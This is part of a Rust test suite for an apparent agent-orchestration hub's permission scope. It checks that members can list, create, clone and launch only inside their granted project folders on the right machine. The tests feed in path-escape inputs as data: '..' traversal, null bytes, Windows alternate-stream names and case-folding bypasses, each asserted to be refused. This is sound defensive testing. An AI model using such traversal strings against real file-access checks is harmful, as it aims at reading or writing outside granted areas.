                    node_id: "n1".into(),
                    hostname: "h".into(),
                    os: "o".into(),
                    build: "b".into(),
                    binary: String::new(),
                    retained_agent_runs: Vec::new(),
                    confinement_sockets: String::new(),
                    confinement_offline: String::new(),
                }),
            ),
        ] {
            full.apply(&e);
            s.admit(&e);
        }
        let cut = s.filter_view(&full);
        assert_eq!(cut.agents.keys().collect::<Vec<_>>(), ["n1/a1"]);
        assert_eq!(cut.checkouts.keys().collect::<Vec<_>>(), ["n1/c1"]);
        assert_eq!(cut.nodes.len(), 1);
        // The same cut, rebuilt from the full view instead of from the stream, is the same scope.
        let rebuilt = Scope::from_view(["n1/mine".to_string()].into(), &full);
        assert_eq!(rebuilt.filter_view(&full), cut);

        let stop = |id: &str| {
            Command::AgentStop(v1::AgentStop {
                agent_id: id.into(),
                stop_helpers: false,
            })
        };
        assert!(s.command_allowed("n1", &stop("a1")));
        let attach = |id: &str| {
            Command::AgentAttach(v1::AgentAttach {
                agent_id: id.into(),
                ..Default::default()
            })
        };
        for scope in [&s, &rebuilt] {
            assert!(scope.command_allowed("n1", &attach("a1")));
            assert!(!scope.command_allowed("n1", &attach("a2")));
            assert!(!scope.command_allowed("n2", &attach("a1")));
        }
        assert!(!s.command_allowed("n1", &stop("a2")));
        assert!(
            !s.command_allowed("n2", &stop("a1")),
            "the same local id on another machine is another agent"
        );
        // Forgetting names the agent by its hub-wide key (ADR-0053): the person's own agent, not another's, on any `target_node`.
        let forget = |id: &str| {
            Command::AgentForget(v1::AgentForget {
                agent_id: id.into(),
            })
        };
        assert!(s.command_allowed("", &forget("n1/a1")));
        assert!(!s.command_allowed("", &forget("n1/a2")));
        assert!(!s.command_allowed("", &forget("a1")));
        let start = |p: &str| {
            Command::AgentStart(v1::AgentStart {
                project_id: p.into(),
                ..Default::default()
            })
        };
        assert!(
            s.command_allowed("n1", &start("mine")) && !s.command_allowed("n1", &start("theirs"))
        );
        let in_worktree = |w: &str| {
            Command::AgentStart(v1::AgentStart {
                project_id: "mine".into(),
                worktree_id: w.into(),
                ..Default::default()
            })
        };
        assert!(
            !s.command_allowed("n1", &in_worktree("someone-elses")),
            "a worktree it cannot place is refused"
        );
        // Anything about a whole machine is the owner's.
        assert!(!s.command_allowed("n1", &Command::NodePolicyGet(v1::NodePolicyGet::default())));
        // ADR-0064 decision 3: so is its workspace clean-up.
        assert!(!s.command_allowed(
            "n1",
            &Command::WorkspacesList(v1::WorkspacesList::default())
        ));
        assert!(!s.command_allowed(
            "n1",
            &Command::WorkspacesClean(v1::WorkspacesClean::default())
        ));
        assert!(!s.command_allowed("n1", &Command::ProjectList(v1::ProjectList::default())));
        assert!(!s.command_allowed("n1", &Command::TerminalOpen(v1::TerminalOpen::default())));
    }

    #[test]
    fn reused_terminal_and_approval_ids_do_not_inherit_stale_grants() {
        let mut projects = BTreeSet::new();
        projects.insert("n1/mine".into());
        let mut s = Scope::from_view(projects, &View::default());
        assert!(s.admit(&ev(
            "n1",
            Body::AgentStarted(v1::AgentStarted {
                agent_id: "a1".into(),
                project_id: "mine".into(),
                ..Default::default()
            }),
        )));
        assert!(s.admit(&ev(
            "n1",
            Body::TerminalOpened(v1::TerminalOpened {
                terminal_id: "t1".into(),
                agent_id: "a1".into(),
                ..Default::default()
            }),
        )));
        assert!(s.admit(&ev(
            "n1",
            Body::ApprovalRequested(v1::ApprovalRequested {
                approval_id: "ap1".into(),
                agent_id: "a1".into(),
                ..Default::default()
            }),
        )));
        // Node restarts: stale terminals and approvals are cleared.
        assert!(s.admit(&ev(
            "n1",
            Body::NodeOnline(v1::NodeOnline {
                node_id: "n1".into(),
                ..Default::default()
            }),
        )));
        assert!(!s.admit(&ev(
            "n1",
            Body::TerminalOpened(v1::TerminalOpened {
                terminal_id: "t1".into(),
                agent_id: String::new(),
                ..Default::default()
            }),
        )));
        assert!(!s.admit(&ev(
            "n1",
            Body::TerminalTitleChanged(v1::TerminalTitleChanged {
                terminal_id: "t1".into(),
                title: "secret".into(),
            }),
        )));
        assert!(!s.command_allowed(
            "n1",
            &Command::TerminalInput(v1::TerminalInput {
                terminal_id: "t1".into(),
                ..Default::default()
            }),
        ));
        assert!(!s.admit(&ev(
            "n1",
            Body::ApprovalRequested(v1::ApprovalRequested {
                approval_id: "ap1".into(),
                agent_id: String::new(),
                ..Default::default()
            }),
        )));
        assert!(!s.admit(&ev(
            "n1",
            Body::ApprovalResolved(v1::ApprovalResolved {
                approval_id: "ap1".into(),
                ..Default::default()
            }),
        )));
    }

    fn checkout_at(node: &str, id: &str, project: &str, path: &str) -> Event {
        ev(
            node,
            Body::CheckoutDiscovered(v1::CheckoutDiscovered {
                checkout_id: id.into(),
                node_id: node.into(),
                project_id: project.into(),
                path: path.into(),
            }),
        )
    }

    fn workspace_at(node: &str, id: &str, project: &str, path: &str, git_root: &str) -> Event {
        ev(
            node,
            Body::WorkspaceRegistered(v1::WorkspaceRegistered {
                workspace_id: id.into(),
                node_id: node.into(),
                project_id: project.into(),
                path: path.into(),
                git_root: git_root.into(),
                ..Default::default()
            }),
        )
    }

    fn list(path: &str) -> Command {
        Command::DirectoryList(v1::DirectoryList {
            path: path.into(),
            authorization: None,
        })
    }

    fn inspect(path: &str, create: bool) -> Command {
        Command::DirectoryInspect(v1::DirectoryInspect {
            path: path.into(),
            create_project_id: create,
            authorization: None,
        })
    }

    fn launch(path: &str, project: &str) -> Command {
        Command::AgentLaunch(v1::AgentLaunch {
            path: path.into(),
            project_id: project.into(),
            kind: "shell".into(),
            ..Default::default()
        })
    }

    /// A member of `n1/mine` (`/srv/mine`, and a repository `/home/eda/web` the hub knows from a start in its `src`) on a hub that also
    /// knows `n1/theirs` (`/srv/theirs`, and `/srv/mine/vendor` inside `mine`) and `n2/mine` (`/srv/mine` on another machine). Built
    /// from the stream and from the view, which must agree.
    fn folder_scopes() -> [Scope; 2] {
        let mut full = View::default();
        let mut s = scope(&["n1/mine"]);
        for e in [
            checkout_at("n1", "c1", "mine", "/srv/mine"),
            checkout_at("n1", "c2", "theirs", "/srv/theirs"),
            checkout_at("n1", "c3", "theirs", "/srv/mine/vendor/"),
            checkout_at("n2", "c1", "mine", "/srv/mine"),
            workspace_at("n1", "w1", "mine", "/home/eda/web/src", "/home/eda/web"),
        ] {
            full.apply(&e);
            s.admit(&e);
        }
        [s, Scope::from_view(["n1/mine".to_string()].into(), &full)]
    }

    #[test]
    fn a_member_chooses_folders_and_starts_agents_inside_a_project_granted_on_that_machine() {
        // ADR-0049 Amendment A (#1049): the project's folders, and any folder below them, on the machine the grant names.
        for s in folder_scopes() {
            for path in [
                "/srv/mine",
                "/srv/mine/",
                "/srv/mine/api",
                "/srv/mine//api/v2",
                "/home/eda/web",
                "/home/eda/web/docs",
            ] {
                assert!(s.command_allowed("n1", &list(path)), "{path}");
                assert!(s.command_allowed("n1", &inspect(path, false)), "{path}");
                assert!(s.command_allowed("n1", &launch(path, "mine")), "{path}");
            }
        }
    }

    #[test]
    fn a_member_is_refused_folders_of_another_project_machine_or_outside_any_project() {
        for s in folder_scopes() {
            for (node, path) in [
                // Another project, beside theirs or inside it (the nearest project folder decides, as the node does).
                ("n1", "/srv/theirs"),
                ("n1", "/srv/theirs/src"),
                ("n1", "/srv/mine/vendor"),
                ("n1", "/srv/mine/vendor/lib"),
                // Outside every project: above it, beside it with a longer name, the home folder (an empty path).
                ("n1", "/srv"),
                ("n1", "/"),
                ("n1", "/srv/mine-old"),
                ("n1", "/home/eda"),
                ("n1", ""),
                // The same folder on another machine, where the grant is not.
                ("n2", "/srv/mine"),
                ("n2", "/srv/mine/api"),
                ("n3", "/srv/mine"),
            ] {
                assert!(!s.command_allowed(node, &list(path)), "{node} {path}");
                assert!(
                    !s.command_allowed(node, &inspect(path, false)),
                    "{node} {path}"
                );
                assert!(
                    !s.command_allowed(node, &launch(path, "mine")),
                    "{node} {path}"
                );
            }
            // A start in their folder names their project, never another one.
            assert!(!s.command_allowed("n1", &launch("/srv/mine/api", "theirs")));
            assert!(!s.command_allowed("n1", &launch("/srv/mine/api", "")));
        }
    }

    #[test]
    fn a_member_cannot_leave_the_project_folder_by_dots_relative_names_or_another_separator() {
        for s in folder_scopes() {
            for path in [
                "/srv/mine/..",
                "/srv/mine/../theirs",
                "/srv/mine/./../theirs",
                "/srv/mine/api/../../theirs",
                "/srv/mine/.",
                "srv/mine",
                "mine",
                "./srv/mine",
                // On Linux `\` is a character of a name: `/srv/mine\..` is a sibling folder of `/srv/mine`, not inside it.
                r"/srv/mine\..\theirs",
                r"/srv/mine\api",
                "/srv/mine/a\0b",
            ] {
                assert!(!s.command_allowed("n1", &list(path)), "{path:?}");
                assert!(!s.command_allowed("n1", &inspect(path, false)), "{path:?}");
                assert!(!s.command_allowed("n1", &launch(path, "mine")), "{path:?}");
            }
            // As a machine's own limits refuse them to a limited device: a new project identity, or one the folder changed.
            assert!(!s.command_allowed("n1", &inspect("/srv/mine", true)));
            assert!(!s.command_allowed(
                "n1",
                &Command::AgentLaunch(v1::AgentLaunch {
                    accept_identity_change: true,
                    ..match launch("/srv/mine", "mine") {
                        Command::AgentLaunch(a) => a,
                        _ => unreachable!(),
                    }
                })
            ));
            // ADR-0134 decision 4 (M3.10): a member's start in their own project may not name an account, nor `none`; the owner's
            // accounts are not theirs to list either.
            assert!(s.command_allowed("n1", &launch("/srv/mine", "mine")));
            for account in ["acct-0123456789abcdef", "none"] {
                assert!(
                    !s.command_allowed(
                        "n1",
                        &Command::AgentLaunch(v1::AgentLaunch {
                            account_id: account.into(),
                            ..match launch("/srv/mine", "mine") {
                                Command::AgentLaunch(a) => a,
                                _ => unreachable!(),
                            }
                        })
                    ),
                    "{account}"
                );
            }
            assert!(!s.command_allowed(
                "n1",
                &Command::AgentAccounts(v1::AgentAccounts {
                    kind: "shell".into(),
                    ..Default::default()
                })
            ));
            // ADR-0154: nor may they list the tool's earlier conversations in their folder or start one of them.
            assert!(!s.command_allowed(
                "n1",
                &Command::AgentSessions(v1::AgentSessions {
                    kind: "claude-code".into(),
                    path: "/srv/mine".into(),
                    ..Default::default()
                })
            ));
            assert!(!s.command_allowed(
                "n1",
                &Command::AgentLaunch(v1::AgentLaunch {
                    resume_session_id: "0f3c2a9e-1b2d-4c5e-8f00-123456789abc".into(),
                    ..match launch("/srv/mine", "mine") {
                        Command::AgentLaunch(a) => a,
                        _ => unreachable!(),
                    }
                })
            ));
        }
    }

    #[test]
    fn a_windows_project_folder_is_matched_by_either_separator_and_never_by_dots() {
        let mut s = scope(&["w1/mine"]);
        s.admit(&checkout_at("w1", "c1", "mine", r"C:\Users\eda\mine"));
        for path in [
            r"C:\Users\eda\mine",
            r"C:\Users\eda\mine\api",
            "C:/Users/eda/mine/api",
        ] {
            assert!(s.command_allowed("w1", &list(path)), "{path}");
        }
        for path in [
            r"C:\Users\eda",
            r"C:\Users\eda\mine\..",
            r"C:\Users\eda\mine\..\other",
            r"C:\Users\eda\mine\...",
            r"C:\Users\eda\mine\api.",
            r"C:\Users\eda\mine\api ",
            r"C:\Users\eda\mine\a:stream",
            r"Users\eda\mine",
            r"\Users\eda\mine",
            r"D:\Users\eda\mine",
        ] {
            assert!(!s.command_allowed("w1", &list(path)), "{path}");
        }
    }

    /// ADR-0171 decision 5 (t-5890 step 3): a member makes a folder or clones only into a folder of a project granted on that machine
    /// (or below it), judged as a listing is; a stop goes only to a machine they work on (whose clone it is is the hub's next check).
    #[test]
    fn a_member_makes_a_folder_or_clones_only_inside_their_projects_folders() {
        let mut s = scope(&["n1/mine"]);
        s.admit(&checkout_at("n1", "c1", "mine", "/srv/mine"));
        s.admit(&checkout_at("n1", "c2", "other", "/srv/other"));
        let make = |parent: &str, name: &str| {
            Command::FolderCreate(v1::FolderCreate {
                parent: parent.into(),
                name: name.into(),
                authorization: None,
            })
        };
        let clone = |parent: &str, name: &str| {
            Command::RepoClone(v1::RepoClone {
                address: "owner/repo".into(),
                parent: parent.into(),
                name: name.into(),
                ..Default::default()
            })
        };
        for parent in ["/srv/mine", "/srv/mine/libs", "/srv/mine/libs/"] {
            assert!(s.command_allowed("n1", &make(parent, "new")), "{parent}");
            assert!(s.command_allowed("n1", &clone(parent, "")), "{parent}");
            assert!(s.command_allowed("n1", &clone(parent, "repo")), "{parent}");
        }
        for parent in [
            "/srv",
            "/srv/other",
            "/srv/other/libs",
            "/srv/mine/..",
            "/srv/mine/../other",
            "/srv/mine/./libs",
            "srv/mine",
            "",
            "/srv/mine\0",
        ] {
            assert!(!s.command_allowed("n1", &make(parent, "new")), "{parent:?}");
            assert!(!s.command_allowed("n1", &clone(parent, "")), "{parent:?}");
        }
        // The same folder on a machine the project is not granted on.
        assert!(!s.command_allowed("n2", &make("/srv/mine", "new")));
        assert!(!s.command_allowed("n2", &clone("/srv/mine", "")));
        // A new folder's name is one plain part; a clone's may be left to the repository's name.
        for name in ["", ".", "..", "../x", "a/b", "a\\b", "x\0"] {
            assert!(
                !s.command_allowed("n1", &make("/srv/mine", name)),
                "{name:?}"
            );
            if !name.is_empty() {
                assert!(
                    !s.command_allowed("n1", &clone("/srv/mine", name)),
                    "{name:?}"
                );
            }
        }
        let stop = Command::RepoCloneCancel(v1::RepoCloneCancel {
            clone_id: "cl-1-0".into(),
        });
        assert!(s.command_allowed("n1", &stop));
        assert!(!s.command_allowed("n2", &stop));
    }

    /// t-5890 step 3: a clone's outcome reaches whoever holds the project its folder is in, and nobody else.
    #[test]
    fn a_clones_outcome_reaches_the_project_whose_folder_it_went_into() {
        let mut s = scope(&["n1/mine"]);
        s.admit(&checkout_at("n1", "c1", "mine", "/srv/mine"));
        s.admit(&checkout_at("n1", "c2", "other", "/srv/other"));
        let finished = |node: &str, path: &str| {
            ev(
                node,
                Body::RepoCloneFinished(v1::RepoCloneFinished {
                    clone_id: "cl-1-0".into(),
                    node_id: node.into(),
                    address: "https://github.com/owner/repo.git".into(),
                    path: path.into(),
                    ..Default::default()
                }),
            )
        };
        assert!(s.admit(&finished("n1", "/srv/mine/repo")));
        for (node, path) in [
            ("n1", "/srv/other/repo"),
            ("n1", "/srv/repo"),
            ("n1", "/srv/mine/../other/repo"),
            ("n2", "/srv/mine/repo"),
            ("n1", ""),
        ] {
            assert!(!s.admit(&finished(node, path)), "{node} {path}");
        }
    }

    #[test]
    fn a_folder_two_projects_were_reported_in_belongs_to_neither() {
        // The node cannot say which project such a folder is (its identity changed), so neither can the hub.
        let mut s = scope(&["n1/mine"]);
        s.admit(&checkout_at("n1", "c1", "mine", "/srv/app"));
        s.admit(&checkout_at("n1", "c2", "renamed", "/srv/app"));
        assert!(!s.command_allowed("n1", &list("/srv/app/src")));
    }

    #[test]
    fn a_folder_answer_reaches_a_member_only_when_the_folder_the_machine_opened_is_theirs() {
        let ok = |r: command_ok::Result| v1::CommandResponse {
            request_id: "r".into(),
            result: Some(command_response::Result::Ok(v1::CommandOk {
                result: Some(r),
            })),
        };
        let entries = |path: &str, parent: &str| {
            ok(command_ok::Result::DirectoryEntries(v1::DirectoryEntries {
                path: path.into(),
                parent: parent.into(),
                entries: vec![v1::DirectoryEntry {
                    name: "x".into(),
                    is_git: false,
                }],
                truncated: false,
            }))
        };
        let info = |path: &str| {
            ok(command_ok::Result::DirectoryInfo(v1::DirectoryInfo {
                path: path.into(),
                project_id: "mine".into(),
                ..Default::default()
            }))
        };
        for s in folder_scopes() {
            // Inside: as answered, with the way up while it stays inside.
            let mut r = entries("/srv/mine/api", "/srv/mine");
            assert!(s.confine_answer("n1", &mut r, None));
            assert_eq!(r, entries("/srv/mine/api", "/srv/mine"));
            // At the project's own folder the way up leads out of it, so it is left out.
            let mut r = entries("/srv/mine", "/srv");
            assert!(s.confine_answer("n1", &mut r, None));
            assert_eq!(r, entries("/srv/mine", ""));
            // A link inside the project that led the machine elsewhere: refused, whatever was asked.
            for mut r in [
                entries("/etc", "/"),
                entries("/srv/theirs", "/srv"),
                entries("/srv/mine/vendor", "/srv/mine"),
                info("/home/eda"),
            ] {
                assert!(!s.confine_answer("n1", &mut r, None), "{r:?}");
            }
            assert!(!s.confine_answer("n2", &mut entries("/srv/mine", "/srv"), None));
            let mut r = info("/srv/mine/api");
            assert!(s.confine_answer("n1", &mut r, None));
            // A refusal from the machine passes as it is; an answer of another kind is not a folder the member may see.
            let mut refused = v1::CommandResponse {
                request_id: "r".into(),
                result: Some(command_response::Result::Err(v1::ErrorInfo {
                    code: "protocol.invalid_message".into(),
                    ..Default::default()
                })),
            };
            assert!(s.confine_answer("n1", &mut refused, None));
            assert!(!s.confine_answer(
                "n1",
                &mut ok(command_ok::Result::Empty(v1::Empty {})),
                None
            ));
        }
    }

    /// ADR-0155: a team statement goes where its board goes, named by the writer it states: a node's own and the hub's restatement of
    /// it alike (its producer is `hub`); another machine's board, or another project, stays out.
    #[test]
    fn a_team_statement_goes_where_its_writers_board_goes() {
        let mut scope = Scope::from_view(BTreeSet::from(["n1/p".to_string()]), &View::default());
        let team = |producer: &str, writer: &str, project: &str| Event {
            producer_id: producer.into(),
            body: Some(Body::TeamChanged(agora_protocol::v1::TeamChanged {
                project_id: project.into(),
                local_board_node_id: writer.into(),
                team_version: 1,
                full: producer == "hub",
                ..Default::default()
            })),
            ..Default::default()
        };
        assert!(scope.admit(&team("n1", "n1", "p")));
        assert!(scope.admit(&team("hub", "n1", "p")));
        assert!(!scope.admit(&team("hub", "n2", "p")));
        assert!(!scope.admit(&team("hub", "n1", "q")));
    }

    /// ADR-0155 slice 2 supplement (t-2128, agora-ac F2): a team change's grant reaches only the owner's full window; every other window
    /// gets the change without it (and whether it ended).
    #[test]
    fn a_team_changes_grant_reaches_only_the_owners_window() {
        let change = Event {
            producer_id: "laptop".into(),
            body: Some(Body::TeamChanged(agora_protocol::v1::TeamChanged {
                project_id: "p".into(),
                local_board_node_id: "laptop".into(),
                team_version: 7,
                grant: Some(Box::new(agora_protocol::v1::TeamGrant {
                    project_id: "p".into(),
                    nonce: "00112233445566778899aabbccddeeff".into(),
                    signature: vec![9; 64],
                    ..Default::default()
                })),
                ..Default::default()
            })),
            ..Default::default()
        };
        assert!(redact_account(&change, true).is_none());
        let Some(Body::TeamChanged(shown)) = redact_account(&change, false).and_then(|e| e.body)
        else {
            panic!("not a team change");
        };
        assert!(shown.grant.is_none());
        assert_eq!(shown.team_version, 7);
        let mut ended = change.clone();
        if let Some(Body::TeamChanged(c)) = &mut ended.body {
            c.grant = None;
            c.grant_ended = true;
        }
        assert!(
            redact_account(&ended, false).is_none(),
            "an end carries nothing to hide"
        );
        // t-3205 S11b: the person who set a grant is the owner's alone too, with or without the grant beside it.
        let mut by = change.clone();
        if let Some(Body::TeamChanged(c)) = &mut by.body {
            c.actor_person_id = "owner".into();
        }
        assert!(redact_account(&by, true).is_none());
        let Some(Body::TeamChanged(shown)) = redact_account(&by, false).and_then(|e| e.body) else {
            panic!("not a team change");
        };
        assert!(shown.grant.is_none() && shown.actor_person_id.is_empty());
        if let Some(Body::TeamChanged(c)) = &mut by.body {
            c.grant = None;
        }
        let Some(Body::TeamChanged(shown)) = redact_account(&by, false).and_then(|e| e.body) else {
            panic!("not a team change");
        };
        assert!(shown.actor_person_id.is_empty());
    }

    #[test]
    fn windows_nested_ungranted_project_cannot_be_bypassed_by_case_f2749() {
        let mut s = Scope::from_view(BTreeSet::from(["w1/outer".into()]), &View::default());
        let co = |project: &str, path: &str| Event {
            producer_id: "w1".into(),
            body: Some(Body::CheckoutDiscovered(v1::CheckoutDiscovered {
                node_id: "w1".into(),
                project_id: project.into(),
                checkout_id: path.into(),
                path: path.into(),
            })),
            ..Default::default()
        };
        s.admit(&co("outer", r"C:\Users\eda\outer"));
        s.admit(&co("secret", r"C:\Users\eda\outer\Secret"));
        assert!(!s.command_allowed(
            "w1",
            &C::DirectoryList(v1::DirectoryList {
                path: r"C:\Users\eda\outer\secret".into(),
                ..Default::default()
            })
        ));
        assert!(s.command_allowed(
            "w1",
            &C::DirectoryList(v1::DirectoryList {
                path: r"C:\Users\eda\OUTER\sub".into(),
                ..Default::default()
            })
        ));
    }

    /// F2749, review: NTFS and APFS also fold letters outside ASCII, so a nested ungranted project whose folder holds `É` is reached by
    /// writing it `é` or `ÉCLAIR` as well; `ß` is not made `SS` by them, and a path that only looks alike is not the project.
    #[test]
    fn windows_nested_ungranted_project_cannot_be_bypassed_by_a_non_ascii_letters_case() {
        let mut s = Scope::from_view(BTreeSet::from(["w1/outer".into()]), &View::default());
        let co = |project: &str, path: &str| Event {
            producer_id: "w1".into(),
            body: Some(Body::CheckoutDiscovered(v1::CheckoutDiscovered {
                node_id: "w1".into(),
                project_id: project.into(),
                checkout_id: path.into(),
                path: path.into(),
            })),
            ..Default::default()
        };
        s.admit(&co("outer", r"C:\Users\eda\outer"));
        s.admit(&co("secret", "C:\\Users\\eda\\outer\\Éclair"));
        s.admit(&co("strasse", "C:\\Users\\eda\\outer\\Straße"));
        let list = |path: &str| {
            s.command_allowed(
                "w1",
                &C::DirectoryList(v1::DirectoryList {
                    path: path.into(),
                    ..Default::default()
                }),
            )
        };
        assert!(!list("C:\\Users\\eda\\outer\\éclair"), "É written é");
        assert!(
            !list("C:\\Users\\eda\\outer\\ÉCLAIR\\deep"),
            "all upper case, below it"
        );
        assert!(
            !list("C:\\Users\\eda\\outer\\straße"),
            "the project that holds ß"
        );
        assert!(
            list("C:\\Users\\eda\\outer\\STRASSE"),
            "ß is not SS: another folder"
        );
        assert!(list("C:\\Users\\eda\\outer\\Eclair"), "E is not É");
    }
}
